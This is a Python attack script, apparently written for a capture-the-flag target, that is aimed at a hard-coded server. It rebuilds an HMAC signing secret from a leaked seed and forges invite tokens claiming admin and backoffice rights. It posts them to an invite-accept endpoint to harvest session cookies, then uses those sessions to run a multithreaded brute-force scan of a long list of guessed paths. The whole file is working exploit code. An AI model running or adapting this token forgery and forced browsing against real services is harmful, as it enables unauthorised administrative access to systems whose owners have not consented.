import base64,hmac,hashlib,json,time,urllib.request,urllib.error,concurrent.futures
B="http://20.207.193.56:8796"
SEED="73c67bc2180e1e64bcbcbf33331b427a"; REL="continuum-2026.12-ga"; PART="renderer-preview-seed"
SECRET=hashlib.sha256(f"{PART}:{REL}:{SEED}".encode()).hexdigest()
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def mk(p):
    c=json.dumps(p,separators=(",",":"),sort_keys=True)
    return b64u(c.encode())+"."+hmac.new(SECRET.encode(),c.encode(),hashlib.sha256).hexdigest()
def accept(E):
    p={"email":E,"role":"admin","scope":"backoffice","exp":int(time.time())+3600}
    for i in range(3):
        try:
            req=urllib.request.Request(B+"/api/invite/accept",data=json.dumps({"token":mk(p)}).encode(),headers={"Content-Type":"application/json"})
            with urllib.request.urlopen(req,timeout=15) as r:
                sc=dict(r.headers).get("Set-Cookie","")
                return sc.split("ct_session=")[1].split(";")[0] if "ct_session=" in sc else None
        except Exception as e:
            time.sleep(0.5)
    return None
emails=["admin@continuum.local","operator@continuum.local","oncall@continuum.local",""]
tokens={}
for E in emails:
    t=accept(E); tokens[E]=t; print("token",E,bool(t),flush=True)
words=["room","rooms","decisions","decision","decision-room","decisions-room","board","boardroom","board-room","warroom","war-room","situation-room","control-room","command-center","backoffice","back-office","admin","flag","secret","hq","executive","executive-room","council","chamber","vault","sanctum","inner-sanctum","the-room","the-room-where-it-happens","where-it-happens","real-decisions","room-of-decisions","war-council","council-chamber","board-of-directors","control-plane","ops-room","incident-room","command-room","crisis-room","briefing-room","conference-room","meeting-room","engine-room","machine-room","server-room","preview-room","backroom","backstage","decision-hall","hall-of-decisions","great-room","main-room","inner-room","inner-circle","smoke-filled-room","oval-office","corner-office","c-suite","board-suite","executive-suite","penthouse","ivory-tower","high-command","high-table","top-table","war-table","map-room","wardroom","ready-room","cockpit","helm","wheelhouse","star-chamber","privy-council","caucus","cloakroom","smoking-room","drawing-room","decision-desk","the-board","the-council","the-cabinet","platform","sre","infra","maintainers","core-team","engineering","vote","ballot","override","approve","promote","decide","enter","access","grant","proof","prove","reach","session","me","whoami","status","config","invite","accept","render","preview","warmup","cache","upstreams","operators","staff","console","panel","dashboard"]
paths=[]
for w in words:
    paths += ["/"+w, "/api/"+w, "/backoffice/"+w, "/internal/"+w, "/room/"+w, "/decisions/"+w]
paths=sorted(set(paths))
print("paths",len(paths),flush=True)
def get(args):
    p,tok=args
    h={"Cookie":"ct_session="+tok,"Authorization":"Bearer "+tok}
    req=urllib.request.Request(B+p,headers=h)
    try:
        with urllib.request.urlopen(req,timeout=10) as r: return p,r.status,r.read(100)
    except urllib.error.HTTPError as e: return p,e.code,e.read(80)
    except Exception as e: return p,-1,str(e)[:40].encode()
for E,tok in tokens.items():
    if not tok: continue
    print("=== scanning with",E,flush=True)
    with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
        for p,st,b in ex.map(get,[(p,tok) for p in paths]):
            if st!=-1 and st!=404 and b"404 Not Found" not in b:
                print("HIT",E,p,st,b[:120],flush=True)
print("DONE")
